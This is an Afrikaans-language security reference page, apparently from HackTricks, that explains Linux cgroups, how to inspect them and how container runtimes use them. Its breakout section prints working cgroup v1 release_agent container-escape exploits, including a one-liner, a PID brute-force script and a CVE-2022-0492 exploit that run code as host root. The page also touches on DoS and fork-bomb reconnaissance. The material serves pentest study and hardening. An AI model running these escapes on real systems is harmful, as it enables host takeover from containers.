# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

Linux **beheer-groepe** is die kernmeganisme wat gebruik word om prosesse saam te groepeer vir rekeningkunde, beperking, prioritisering en beleidsafdwinging. As naamruimtes hoofsaaklik daaroor gaan om die aansig van hulpbronne te isoleer, gaan cgroups hoofsaaklik daaroor om te beheer **hoeveel** van daardie hulpbronne ’n stel prosesse mag verbruik en, in sommige gevalle, **met watter klasse hulpbronne** hulle enigsins mag omgaan. Houers maak voortdurend op cgroups staat, selfs wanneer die gebruiker nooit direk daarna kyk nie, want byna elke moderne looptydomgewing het ’n manier nodig om vir die kern te sê: "hierdie prosesse behoort aan hierdie werklas, en dit is die hulpbronreëls wat daarop van toepassing is".

Daarom plaas houerenjins ’n nuwe houer in sy eie cgroup-subboom. Sodra die prosesboom daar is, kan die looptydomgewing geheue beperk, die aantal PID’s beperk, SVE-gebruik weeg, I/O reguleer en toegang tot toestelle beperk. In ’n produksieomgewing is dit noodsaaklik vir sowel veiligheid in ’n multihuurderomgewing as eenvoudige operasionele higiëne. ’n Houer sonder betekenisvolle hulpbronbeheer kan dalk geheue uitput, die stelsel met prosesse oorlaai of SVE en I/O monopoliseer op maniere wat die gasheer of naburige werklaste onstabiel maak.

Vanuit ’n sekuriteitsperspektief is cgroups om twee afsonderlike redes belangrik. Eerstens maak swak of ontbrekende hulpbronlimiete eenvoudige diensweieringsaanvalle moontlik. Tweedens het sommige cgroup-kenmerke, veral in ouer **cgroup v1** -opstellings, histories kragtige ontsnappingsmeganismes geskep wanneer hulle van binne ’n houer skryfbaar was.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 teenoor v2

Daar is twee belangrike cgroup-modelle in gebruik. **cgroup v1** stel verskeie beheerderhiërargieë bloot, en ouer beskrywings van uitbuitings draai dikwels om die vreemde en soms buitensporig kragtige semantiek wat daar beskikbaar is. **cgroup v2** bring ’n meer verenigde hiërargie en oor die algemeen skoner gedrag. Moderne verspreidings verkies toenemend cgroup v2, maar gemengde of verouderde omgewings bestaan steeds, wat beteken dat albei modelle steeds relevant is wanneer werklike stelsels beoordeel word.

Die verskil is belangrik omdat sommige van die bekendste verhale oor ontsnapping uit houers, soos misbruik van **`release_agent`** in cgroup v1, baie spesifiek met ouer cgroup-gedrag verband hou. ’n Leser wat ’n cgroup-uitbuiting op ’n blog sien en dit dan blindelings op ’n moderne stelsel wat slegs cgroup v2 gebruik toepas, sal waarskynlik verkeerd verstaan wat werklik op die teiken moontlik is.

Vir cgroup v2-naamruimtebetredingsmisbruik waarby ’n geërfde migrasiebeskrywer betrokke is, sien [cgroup-naamruimte](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Inspeksie

Die vinnigste manier om te sien waar jou huidige dop geleë is, is:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Die lêer `/proc/self/cgroup` wys die cgroup-paaie wat met die huidige proses geassosieer word. Op ’n moderne gasheer met cgroup v2 sal jy dikwels ’n verenigde inskrywing sien. Op ouer of hibriedgasheerstelsels sal jy moontlik verskeie v1-beheerderpaaie sien. Sodra jy die pad ken, kan jy die ooreenstemmende lêers onder `/sys/fs/cgroup` inspekteer om die limiete en huidige gebruik te sien.

Op ’n cgroup v2-gasheer is die volgende opdragte nuttig:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Hierdie lêers wys watter beheerders bestaan en watter aan kind-cgroups gedelegeer is. Hierdie delegeringsmodel is belangrik in wortellose en systemd-bestuurde omgewings, waar die looptyd dalk net die subset van cgroup-funksionaliteit kan beheer wat die ouerhiërargie werklik delegeer.

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

Een manier om cgroups in die praktyk waar te neem, is om ’n houer met ’n geheuebeperking te laat loop:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Jy kan ook ’n houer met ’n PID-beperking probeer:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Hierdie voorbeelde is nuttig omdat dit help om die looptydvlag aan die kern se lêerkoppelvlak te koppel. Die looptyd dwing nie die reël op magiese wyse af nie; dit skryf die relevante cgroup-instellings en laat die kern dit dan op die prosesboom afdwing.

## <span class="translation-source-anchor" id="runtime-usage"></span>Gebruik in looptye

Docker, Podman, containerd en CRI-O maak almal staat op cgroups as deel van normale werking. Die verskille gaan gewoonlik nie daaroor of hulle cgroups gebruik nie, maar oor **watter verstekke hulle kies**, **hoe hulle met systemd in wisselwerking tree**, **hoe wortellose delegering werk**, en **hoeveel van die konfigurasie op die enjinvlak teenoor die orkestreringsvlak beheer word**.

In Kubernetes word hulpbronversoeke en -limiete uiteindelik cgroup-konfigurasie op die nodus. Die pad van Pod-YAML tot kernafdwinging loop deur die kubelet, die CRI-looptyd en die OCI-looptyd, maar cgroups bly die kernmeganisme wat die reël uiteindelik toepas. In Incus/LXC-omgewings word cgroups ook intensief gebruik, veral omdat stels houers dikwels ’n ryker prosesboom en meer VM-agtige operasionele verwagtinge bied.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Wankonfigurasies en ontsnappings

Die klassieke cgroup-sekuriteitsverhaal gaan oor die skryfbare **cgroup v1 `release_agent`** -meganisme. In daardie model kon die kern uiteindelik ’n aanvallergekose pad in die gasheer se aanvanklike naamruimtes uitvoer wanneer die cgroup leeg geraak het, indien ’n aanvaller na die regte cgroup-lêers kon skryf, `notify_on_release` kon aktiveer en die pad wat in `release_agent` gestoor is, kon beheer. Daarom lê ouer uiteensettings soveel klem op die skryfbaarheid van cgroup-beheerders, monteringsopsies en naamruimte-/vermoë-voorwaardes.

Selfs wanneer `release_agent` nie beskikbaar is nie, is cgroup-foute steeds belangrik. Te wyd toegelate toestemmings vir toestelle kan veroorsaak dat toestelle op die gasheer vanuit die houer bereikbaar is. Ontbrekende geheue- en PID-limiete kan eenvoudige kode-uitvoering in ’n DoS-aanval op die gasheer omskep. Swak cgroup-delegering in wortellose scenario’s kan verdedigers ook mislei om te dink dat ’n beperking bestaan, terwyl die looptyd dit nooit werklik kon toepas nie.

### <span class="translation-source-anchor" id="release_agent-background"></span>Agtergrond oor `release_agent`

Die `release_agent`-tegniek is slegs van toepassing op **cgroup v1**. Die basiese idee is dat wanneer die laaste proses in ’n cgroup eindig en `notify_on_release=1` ingestel is, die kern die program uitvoer waarvan die pad in `release_agent` gestoor is. Daardie uitvoering vind plaas in die **aanvanklike naamruimtes op die gasheer**, en dit is wat ’n skryfbare `release_agent` in ’n ontsnappingsmeganisme uit ’n houer omskep.

Vir die tegniek om te werk, benodig die aanvaller oor die algemeen:

- ’n skryfbare **cgroup v1** -hiërargie
- die vermoë om ’n kind-cgroup te skep of te gebruik
- die vermoë om `notify_on_release` in te stel
- die vermoë om ’n pad na `release_agent` te skryf
- ’n pad wat vanuit die gasheerstelsel se perspektief na ’n uitvoerbare lêer verwys

### <span class="translation-source-anchor" id="classic-poc"></span>Klassieke PoC

Die historiese eenreël-PoC is:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Hierdie PoC skryf ’n loonvragpad na `release_agent`, aktiveer cgroup-vrystelling en lees dan die uitvoerlêer terug wat op die gasheerstelsel gegenereer is.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Stapsgewyse verduideliking

Dieselfde idee is makliker om te verstaan wanneer dit in stappe opgebreek word.<sup>[[1]](#references)</sup>

1. Skep en berei ’n skryfbare cgroup voor:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Identifiseer die gasheerpad wat met die houer se lêerstelsel ooreenstem:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Plaas ’n loonvrag wat vanaf die gasheerpad sigbaar sal wees:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Aktiveer uitvoering deur die cgroup leeg te maak:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Die gevolg is dat die loonvrag aan die gasheerkant met die gasheer se wortelvoorregte uitgevoer word. In ’n werklike uitbuiting skryf die loonvrag gewoonlik ’n bewyslêer, begin dit ’n omgekeerde dop of wysig dit die gasheer se toestand.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Relatiewe-pad-variant met `/proc/<pid>/root`

In sommige omgewings is die gasheerpad na die houer se lêerstelsel nie voor die hand liggend nie of word dit deur die stoordrywer verberg. In daardie geval kan die loonvragpad deur `/proc/<pid>/root/...` uitgedruk word, waar `<pid>` ’n gasheer-PID is wat aan ’n proses in die huidige houer behoort. Dit is die grondslag van die relatiewe-pad-bruteforse-variant:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Die belangrike truuk hier is nie die brute force self nie, maar die padformaat: `/proc/<pid>/root/...` laat die kern ’n lêer binne die houer se lêerstelsel vanuit die gasheerruimtenaamruimte vind, selfs wanneer die direkte gasheerbergingpad nie vooraf bekend is nie.

### CVE-2022-0492-variant

In 2022 het CVE-2022-0492 getoon dat skryf na `release_agent` in cgroup v1 nie behoorlik vir `CAP_SYS_ADMIN` in die **aanvanklike** gebruikersnaamruimte nagegaan is nie. Dit het die tegniek op kwesbare kerne heelwat meer toeganklik gemaak, omdat ’n houerproses wat ’n cgroup-hiërargie kon monteer, na `release_agent` kon skryf sonder om reeds voorregte in die gasheer se gebruikersnaamruimte te hê.<sup>[[3]](#references)</sup>

Minimale uitbuiting:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Op ’n kwesbare kern voer die gasheer `/proc/self/exe` met gasheerwortelvoorregte uit.

Om dit prakties te misbruik, begin deur te kyk of die omgewing steeds skryfbare cgroup-v1-paaie of gevaarlike toestेलtoegang blootstel:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

As `release_agent` teenwoordig en skryfbaar is, bevind jy jou reeds op die terrein van verouderde ontsnappingsmetodes:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

As die cgroup-pad self nie ’n ontsnapping moontlik maak nie, is die volgende praktiese gebruik dikwels ’n diensweiering of verkenning:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Hierdie opdragte wys vinnig of die werklading ruimte het om ’n vurk-bom te begin, geheue aggressief te verbruik of ’n skryfbare verouderde cgroup-koppelvlak te misbruik.

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Wanneer jy ’n teiken beoordeel, is die doel van die cgroup-kontroles om vas te stel watter cgroup-model gebruik word, of die houer skryfbare beheerderpaaie sien, en of ou ontsnappingsprimitiewe soos `release_agent` enigsins ter sake is.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Wat hier interessant is:

- As `mount | grep cgroup` **cgroup v1** wys, is ouer beskrywings van ontsnappings meer ter sake.
- As `release_agent` bestaan en bereikbaar is, verdien dit onmiddellik ’n dieper ondersoek.
- As die sigbare cgroup-hiërargie skryfbaar is en die houer ook sterk vermoëns het, verdien die omgewing ’n baie deegliker ondersoek.

As jy **cgroup v1**, skryfbare beheerder-koppelings en ’n houer ontdek wat ook sterk vermoëns of swak seccomp-/AppArmor-beskerming het, verdien daardie kombinasie noukeurige aandag. cgroups word dikwels as ’n vervelige onderwerp oor hulpbronbestuur beskou, maar histories was hulle deel van sommige van die leersaamste ontsnappingskettings uit houers, juis omdat die grens tussen "hulpbronbeheer" en "invloed op die gasheer" nie altyd so duidelik was as wat mense aangeneem het nie.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Looptydstandaarde

| Looptyd / platform | Verstektoestand | Verstekgedrag | Algemene handmatige verswakking |
| --- | --- | --- | --- |
| Docker Engine | By verstek geaktiveer | Houers word outomaties in cgroups geplaas; hulpbronlimiete is opsioneel, tensy dit met vlae gestel word | deur `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` weg te laat |
| Podman | By verstek geaktiveer | `--cgroups=enabled` is die verstek; die verstek vir cgroup-naamruimtes wissel volgens cgroup-weergawe (`private` op cgroup v2, `host` op sommige cgroup v1-opstellings) | `--cgroups=disabled`, `--cgroupns=host`, minder streng toestemmings vir toestelle, `--privileged` |
| Kubernetes | By verstek deur die looptydomgewing geaktiveer | Peule en houers word deur die nodus se looptydomgewing in cgroups geplaas; fynmazige hulpbronbeheer hang af van `resources.requests` / `resources.limits` | die weglating van hulpbronversoeke/-limiete, bevoorregte toegang tot toestelle, verkeerde konfigurasie van die looptydomgewing op gasheervlak |
| containerd / CRI-O | By verstek geaktiveer | cgroups is deel van normale lewensiklusbestuur | direkte looptydomgewing-konfigurasies wat toestelbeheer verslap of verouderde skryfbare cgroup v1-koppelvlakke blootstel |

Die belangrike onderskeid is dat **die bestaan van cgroups** gewoonlik die verstek is, terwyl **bruikbare hulpbronbeperkings** dikwels opsioneel is, tensy dit uitdruklik gekonfigureer word.



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Verstaan Docker-houerontsnappings](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Ontsnapping uit ’n bevoorregte houer – Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nuwe Linux-kwesbaarheid CVE-2022-0492 wat Cgroups raak: Kan houers ontsnap?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
